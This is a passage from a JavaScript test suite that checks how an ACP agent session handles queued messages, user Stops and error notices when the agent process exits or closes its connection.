      assertQueueFailed(s, ev, { turnRe: /^ACP agent error: ACP connection closed/, noticeText: notice.message })
      await laterSendIsRefused(s, ev)
    })
  })

  it('a real process that closes stdout and exits 100 ms later: whichever signal comes first, the queue is failed once', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const { turn } = await queueTwoBehind(s, 'CLOSE_STDOUT_THEN_EXIT:7:100')
      await seeDeath(s, ev)
      await within(turn, 10000, 'the turn to end')
      // Only what holds in either order: the text and its place depend on which signal won.
      const deq = ev.filter(([e]) => e === 'message_dequeued').map(([, p]) => [p.clientMessageId, p.reason, p.queueLength])
      assert.deepEqual(deq, [['q1', 'cancelled', 1], ['q2', 'cancelled', 0]])
      const errs = ev.filter(([e]) => e === 'error').map(([, p]) => p.message)
      assert.equal(errs.filter((m) => /not sent/.test(m)).length, 1, errs.join(' | '))
      assert.equal(ev.filter(([e]) => e === 'result').length, 0, 'nothing delivered')
      assert.equal(s._outgoingQueue.length, 0)
    })
  })

  it('order 3: the exit is seen first, while the turn is active and the connection is open', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const holding = new Promise((resolve) => s.once('stream_start', resolve))
      // Left pending on purpose: the agent never answers; destroy() settles it.
      s.sendMessage('HANG_UNTIL_CANCEL', [])
      await within(holding, 10000, 'the agent to hold the turn')
      await within(s.sendMessage('STOP_REASON:end_turn', [], { clientMessageId: 'q1' }), 10000, 'the first message to queue')
      await within(s.sendMessage('STOP_REASON:end_turn', [], { clientMessageId: 'q2' }), 10000, 'the second message to queue')
      assert.ok(s._activeTurn && s._connection, 'the turn is active and the connection open when the exit is seen')
      const noticeP = noticeOf(s)
      s._onChildExit(7, null, '')
      const notice = await within(noticeP, 10000, 'the notice')
      // `turn` stays pending: the agent still holds the prompt on an open connection;
      // destroy() closes the connection and settles it.
      assert.equal(notice.message, '2 queued messages were not sent: the agent exited')
      assertQueueFailed(s, ev, { turnRe: /^ACP agent ".*" exited unexpectedly \(code=7\)/, noticeText: notice.message })
      await laterSendIsRefused(s, ev)
    })
  })

  it('with one message queued the notice is singular', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const holding = new Promise((resolve) => s.once('stream_start', resolve))
      const turn = s.sendMessage('HANG_UNTIL_CANCEL', [])
      await within(holding, 10000, 'the agent to hold the turn')
      await within(s.sendMessage('x', [], { clientMessageId: 'only' }), 10000, 'the message to queue')
      const ev = capture(s, ['error'])
      const noticeP = noticeOf(s)
      // A death by signal, driven through the session's own exit handler (no signal is sent).
      s._onChildExit(null, 'SIGTERM', '')
      assert.equal((await within(noticeP, 10000, 'the notice')).message, '1 queued message was not sent: the agent exited')
      const errs = ev.map(([, p]) => p.message)
      assert.ok(/exited unexpectedly \(code=null signal=SIGTERM\)/.test(errs[0]), `the turn failure names the signal: ${errs[0]}`)
      assert.ok(turn instanceof Promise)
    })
  })

  it('after Stop the turn ends as stopped, so the notice carries the full reason', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const stopped = []
      s.on('stopped', () => stopped.push(1))
      const holding = new Promise((resolve) => s.once('stream_start', resolve))
      const turn = s.sendMessage('HANG_UNTIL_CANCEL', [])
      await within(holding, 10000, 'the agent to hold the turn')
      // The state between Stop and the agent's answer: the stop flag is set, the turn is
      // still active, and a new message queues behind it. (interrupt() would also tell
      // the agent to cancel, which would let it answer: not a forced order.)
      s.markIntentionalStop()
      await within(s.sendMessage('x', [], { clientMessageId: 'only' }), 10000, 'the message to queue')
      const noticeP = noticeOf(s)
      s._onChildExit(7, null, '')
      const notice = await within(noticeP, 10000, 'the notice')
      assert.equal(stopped.length, 1, 'the turn ended as stopped')
      assert.ok(/^1 queued message was not sent: ACP agent ".*" exited unexpectedly \(code=7\)/.test(notice.message), notice.message)
      const errs = ev.filter(([e]) => e === 'error').map(([, p]) => p.message)
      assert.deepEqual(errs, [notice.message], 'the notice is the only error: the reason is shown once')
      assert.deepEqual(ev.filter(([e]) => e === 'message_dequeued').map(([, p]) => [p.clientMessageId, p.reason]), [['only', 'cancelled']])
      assert.ok(turn instanceof Promise)
    })
  })

  it('#9805: after Stop, an exit with nothing queued tells the person once, with the exit code', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const stopped = []
      s.on('stopped', () => stopped.push(1))
      const holding = new Promise((resolve) => s.once('stream_start', resolve))
      const turn = s.sendMessage('HANG_UNTIL_CANCEL', [])
      await within(holding, 10000, 'the agent to hold the turn')
      // Stop armed, agent has not answered the cancel yet (see the queued variant above).
      s.markIntentionalStop()
      s._onChildExit(7, null, '')
      await settle()
      assert.equal(stopped.length, 1, 'the turn ended as stopped')
      const errs = ev.filter(([e]) => e === 'error').map(([, p]) => p.message)
      assert.equal(errs.length, 1, `exactly one notice: ${errs.join(' | ')}`)
      assert.ok(/^ACP agent ".*" exited unexpectedly \(code=7\)/.test(errs[0]), errs[0])
      assert.equal(ev.filter(([e]) => e === 'message_dequeued').length, 0)
      assert.ok(turn instanceof Promise)
    })
  })

  it('#9805: a Stop the agent answers normally shows no error', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const holding = new Promise((resolve) => s.once('stream_start', resolve))
      const turn = s.sendMessage('HANG_UNTIL_CANCEL', [])
      await within(holding, 10000, 'the agent to hold the turn')
      await s.interrupt()
      await within(turn, 10000, 'the turn to end')
      await settle()
      assert.equal(ev.filter(([e]) => e === 'error').length, 0)
    })
  })

  it('with nothing queued the death adds no queued-sends notice (agent dies mid-turn)', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const turn = s.sendMessage('CLOSE_STDOUT_THEN_EXIT:7:100', [])
      await within(new Promise((resolve) => s.once('error', resolve)), 10000, 'the turn failure')
      await within((async () => { while (!s._teardownReported) await settle() })(), 10000, 'the exit report')
      await within(turn, 10000, 'the turn to end')
      assert.equal(s._connectionClosedGraceTimer, null)
      await settle()
      const errs = ev.filter(([e]) => e === 'error').map(([, p]) => p.message)
      assert.ok(errs.length >= 1 && errs.every((m) => !/not sent/.test(m)), errs.join(' | '))
      assert.equal(errs.filter((m) => /exited unexpectedly \(code=7\)/.test(m)).length, 1, `the exit is reported once: ${errs.join(' | ')}`)
      assert.equal(ev.filter(([e]) => e === 'message_dequeued').length, 0)
    })
  })

  it('an exit while idle with nothing queued reports once', async () => {
    await withSession({ graceMs: LONG_GRACE_MS }, async (s) => {
      const ev = watch(s)
      const conn = s._connection
      await within(s.sendMessage('EXIT_AFTER_TURN:5:50', []), 10000, 'the turn to end')
      await within((async () => { while (!s._teardownReported) await settle() })(), 10000, 'the report')
      await within(conn.closed, 10000, 'the connection to close')
      assert.equal(s._connectionClosedGraceTimer, null)
      await settle()
      const errs = ev.filter(([e]) => e === 'error').map(([, p]) => p.message)
      assert.equal(errs.length, 1, errs.join(' | '))
      assert.equal(ev.filter(([e]) => e === 'message_dequeued').length, 0)
    })
  })

  it('destroy right after the death is clean and says nothing more', async () => {
    const { s, cleanup } = mkSession()
    s._connectionClosedGraceMs = LONG_GRACE_MS
    await within(s.start(), 10000, 'the session to start')
    const pid = s._child.pid
    const ev = watch(s)
    const holding = new Promise((resolve) => s.once('stream_start', resolve))
    const turn = s.sendMessage('HANG_UNTIL_CANCEL', [])
    await within(holding, 10000, 'the agent to hold the turn')
    await within(s.sendMessage('x', [], { clientMessageId: 'q1' }), 10000, 'the message to queue')
    s._onChildExit(7, null, '')
    await within(s.destroy(), 10000, 'the session to be destroyed')
    await within(turn.catch(() => {}), 10000, 'the turn to settle')
    cleanup()
    await within((async () => { while (!isGone(pid)) await settle() })(), 10000, 'the agent process to be gone')
    assert.equal(s._connectionClosedGraceTimer, null)
    await settle()
    const errs = ev.filter(([e]) => e === 'error').map(([, p]) => p.message)
    assert.equal(errs.filter((m) => /not sent/.test(m)).length, 1, `one notice: ${errs.join(' | ')}`)
    assert.equal(s._outgoingQueue.length, 0)
  })
})

// #10076 -- which ACP stop reasons answer a user Stop with a synthesized result.
describe('AcpSession -- a user Stop after output (#10076)', () => {
  function stopAfterOutput(stopReason) {
    const { s, cleanup } = mkSession()
    s.on('error', () => {})
    const ev = capture(s, ['result', 'stopped'])
    s._isBusy = true
    s._activeTurn = { messageId: 'm-1', thinkingMessageId: null, didStreamStart: false }
    s._turnAbort = new AbortController()
    s.emit('stream_delta', { messageId: 'm-1', delta: 'hi' })
    s.markStopRequested()
    s.markIntentionalStop()
    s._finishTurn({ stopReason })
    cleanup()
    return ev.map(([e, p]) => [e, p])
  }
  it('cancelled: a synthesized result with endedByStop, then stopped', () => {
    const ev = stopAfterOutput('cancelled')
    assert.deepEqual(ev.map(([e]) => e), ['result', 'stopped'])
    assert.equal(ev[0][1].endedByStop, true)
    assert.equal(ev[0][1].turnOutcome, undefined)
  })
  for (const reason of ['end_turn', 'refusal', 'max_tokens']) {
    it(`${reason} racing an armed Stop: no result (the turn did not end because of the Stop)`, () => {
      assert.deepEqual(stopAfterOutput(reason).map(([e]) => e), ['stopped'])
    })
  }
})
